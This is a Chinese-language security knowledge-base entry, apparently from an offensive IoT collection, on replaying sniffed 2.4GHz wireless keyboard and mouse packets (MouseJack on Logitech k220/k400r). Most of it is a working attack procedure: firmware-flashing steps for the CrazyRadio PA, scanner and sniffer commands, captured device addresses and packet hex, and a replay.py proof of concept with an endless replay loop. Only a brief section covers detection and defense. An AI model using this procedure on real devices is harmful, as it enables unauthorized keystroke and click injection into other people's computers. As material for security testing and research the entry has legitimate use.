---
id: iot-protocol-wireless-keyboard-mouse-nrf24-mousejack-sniff-replay
title: 2.4GHz 无线键鼠重放攻击：CrazyRadio PA + MouseJack/nrf24 固件嗅探 MAC 与按键包，replay.py 回放点击/按键（罗技 k220/k400r 实测）
type: scenario
domain: iot
path: iot/protocol
technique: wireless-keyboard-mouse-nrf24-sniff-replay
tags:
- iot
- wireless
- 2.4ghz
- nrf24
- mousejack
- crazyradio
- replay-attack
- keyboard
- mouse
- sniffer
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1328
  verified_at: '2026-12-16T18:01:46+08:00'
  notes: 已对照原文核对（content.md 全文 + 9 张图：bootloader timeout=2000 修改、nrf24-scanner、nrf24-sniffer 抓包输出、logging.DEBUG 与 launch.json、nrf24-network-mapper 星形扫描、replay.py 修复 try_address=address[0:] 与 Sending Payload 终端）：MAC B0:58:31:49:A4/D5:97:92:C1:07/55:11:BE:0B:B4、左右键与空格包 hex、CrazyRadio 1915:7777→0101→0102 流程、KB 设备 id、以及 Dell KM714 失效观察均与原文/截图一致；原文无 CVE、无受影响软件版本，未设 affected_versions。dedup top 为自身 duplicate，其余（BLE OTA nRF Sniffer、Android HCI、ESP32 RF 帧、BadUSB 等）均 new 非同链，保留合理。skipped 三条（固件烧录/编译教程、KM714 失效现象、network-mapper 地址 bug 调试细节）处理合理。
url: /docs/iot/protocol/iot-protocol-wireless-keyboard-mouse-nrf24-mousejack-sniff-replay/
draft: false
kb_aliases:
- 无线键鼠重放攻击
- MouseJack
- CrazyRadio PA
- nrf24-sniffer
- nrf24 键鼠重放
- 2.4GHz 键鼠嗅探重放
---

## 一句话结论

不少 2.4GHz 无线键鼠使用 nRF24 类专有协议明文传输按键包且无防重放校验：用 CrazyRadio PA（刷 nrf-research 固件支持伪混杂模式）扫描/嗅探目标设备 MAC 与点击/按键数据包后，把要重放的 hex 包写入 pack.log，用 replay.py 按同一地址与可用信道发送即可在目标主机上重现鼠标点击/键盘输入——原文对罗技 k220、k400r 实测重放成功。

## 原理

- **通信模型**：无线键鼠在 2.4GHz ISM 频段用专有协议通信：按键或移动时把相应射频数据包发给无线接收器，由接收器经 USB HID 与 PC 交互。
- **嗅探格式**（原文 nrf24-sniffer 输出）：`信道 包长 MAC(5B) payload`。例：右键点击 `[..] 32 10 B0:58:31:49:A4 00:C2:02:00:00:00:00:00:00:3C` 后跟 `32 10 B0:58:31:49:A4 00:4F:00:00:55:00:00:00:00:5C`；松开为 `00:C2:00:...:3E`；左键点击 `00:C2:01:...:3D`；键盘空格按下为 `65 22 55:11:BE:0B:B4 00:D3:1A:EB:F6:4C:3A:4C:77:C7:28:4F:CB:18:00:00:00:00:00:00:00:C8` 等。
- **为什么能重放**：协议若没有随机数/序列号/计数器的防重放校验，接收器对同一 5 字节地址、同一信道上的历史包仍会接受并上报给系统 → 攻击者用 nRF24 硬件（进入相同 sniffer 模式的 CrazyRadio PA）按原 payload 重发，就能重复触发点击/按键。
- **原文实测**：罗技 k220（键盘/鼠标）、罗技 k400r 无触控键盘均可重放；若在发送前加 `while True` 无限循环则成为持续“重放干扰”效果。
- **异常观察**：Dell KM714 在运行 `nrf24-network-mapper.py` 星形网络扫描（把地址最后一个字节遍历 256 值）时，键鼠会失效、重新拔插接收器才能恢复（原文怀疑是键鼠固件问题，未纳入重放链）。

## 触发条件

- 目标 2.4GHz 无线键鼠（nRF24 兼容协议）无防重放，接收器接受历史包。
- 攻击者能在近距离嗅探到一次目标按键/点击包，并获知 5 字节 MAC 地址（nrf24-scanner 扫描）与信道。
- 具备 CrazyRadio PA + nrf-research-firmware（伪混杂模式）+ mousejack 工具链。

## 利用步骤

1. 硬件准备：CrazyRadio PA 初始 lsusb 为 `1915:7777`；烧录 crazyradio-firmware——`python usbtools/launchBootloader.py` 启动 bootloader（如报 timeout，把 launch 脚本里的超时改大，如 `handle.controlMsg(0x40, 0xFF, (), value=0, index=0, timeout=2000)`），`python usbtools/nrfbootload.py flash cradio-0.53.bin` 烧录后重插（id 变 `1915:0101`）；再克隆编译 mousejack（`make && make install`），设备变为伪混杂模式（id `1915:0102`）。
2. 扫描无线设备：在 nrf-research-firmware/tools 下 `sudo python nrf24-scanner.py`，从输出中识别目标键鼠 MAC（例 `B0:58:31:49:A4`、`D5:97:92:C1:07`、`55:11:BE:0B:B4`）。
3. 针对性嗅探：`sudo python nrf24-sniffer.py -a B0:58:31:49:A4`，对目标做右键点击/松开、左键点击/松开、空格按下/松开等操作，记录对应数据包。
4. 写 pack.log：把要重放的 payload 行（冒号分隔 hex）写入 `pack.log`。
5. 运行 `sudo python replay.py -a B0:58:31:49:A4`：脚本先 ping 出可用信道，再按 pack.log 逐行 `a2b_hex` 后循环发送 → 目标主机重现对应点击/按键。
6. 每次执行完脚本后需要重新插拔 CrazyRadio PA 设备。

## PoC

原文 replay.py 的关键改动（对 nrf-research-firmware 官方脚本的修复）：官方 `try_address = chr(b) + address[1:]` 会把地址最后一字节改成遍历值（b=0 时变成 0x00 → 永远 ping 不通），应保留原地址 `address[0:]`：

```python
# 修 bug：不要改写 addr 最后一字节
try_address = address[0:]

def Ping():
    channels_t = []
    for p in range(common.args.passes):
        for b in range(4):
            try_address = address[0:]
            common.radio.enter_sniffer_mode(try_address)
            for c in range(len(common.args.channels)):
                common.radio.set_channel(common.args.channels[c])
                if common.radio.transmit_payload(ping_payload, ack_timeout, retries):
                    channels_t.append(common.channels[c])
    return channels_t

def airplay(sendpayload, get_channels, data):
    for p in range(common.args.passes):
        for b in range(4):
            try_address = address[0:]
            common.radio.enter_sniffer_mode(try_address)
            for c in range(len(get_channels)):
                common.radio.set_channel(get_channels[c])
                while True:                       # 持续重放
                    if common.radio.transmit_payload(sendpayload, ack_timeout, retries):
                        print('Sending Payload:'+' '+data)

def run():
    get_channels = list(set(Ping()))
    payloads = ReadPack()                          # 读 pack.log 每行
    for payload in payloads:
        data = payload.strip('\n')
        payload = binascii.a2b_hex(data.replace(':', ''))
        airplay(payload, get_channels, data)
```

pack.log 示例（右键点击/松开，原文）：

```text
00:C2:02:00:00:00:00:00:00:3C
00:4F:00:00:55:00:00:00:00:5C
00:C2:00:00:00:00:00:00:00:3E
00:4F:00:00:55:00:00:00:00:5C
```

执行：

```text
sudo python nrf24-scanner.py
sudo python nrf24-sniffer.py -a B0:58:31:49:A4
sudo python replay.py -a B0:58:31:49:A4
```

换一个键鼠（k400r）时把地址换成嗅探到的 `D5:97:92:C1:07` 并更新 pack.log 即可。

## 变体与关联

- 变体：pack.log 换任意已录动作（键盘按键、鼠标点击/移动）即可重放任意操作；加无限循环变成持续重放干扰（原文）。
- 关联：`iot-protocol-ble-smart-bulb-att-write-replay`（BLE GATT 抓包重放）、`iot-protocol-can-replay-candump-canplayer`（CAN 重放）、`iot-protocol-pkes-rf-relay-lf-uhf-unlock`（射频中继）、`iot-protocol-ble-ota-nrf-sniffer-capture`（nRF Sniffer 抓包）。
- 边界：只对无防重放（加密/滚动码/序列号）的键鼠有效；Dell KM714 的星形扫描后键鼠失效属异常现象（需重插接收器恢复），未证明可重放，不纳入。

## 检测与防御

- 防御：选用带防重放/双向认证/加密（滚动码）的无线键鼠；缩短接收器与键鼠距离；敏感主机使用有线或安全模式设备。
- 检测：无线环境出现同一 payload 高频重复的 RF 包；USB HID 出现非用户操作产生的点击/输入；CrazyRadio/nrf24 伪混杂模式设备接入特征。
- 测试注意：每次脚本执行后重插 CrazyRadio PA；嗅探需目标设备当时产生按键/移动事件。
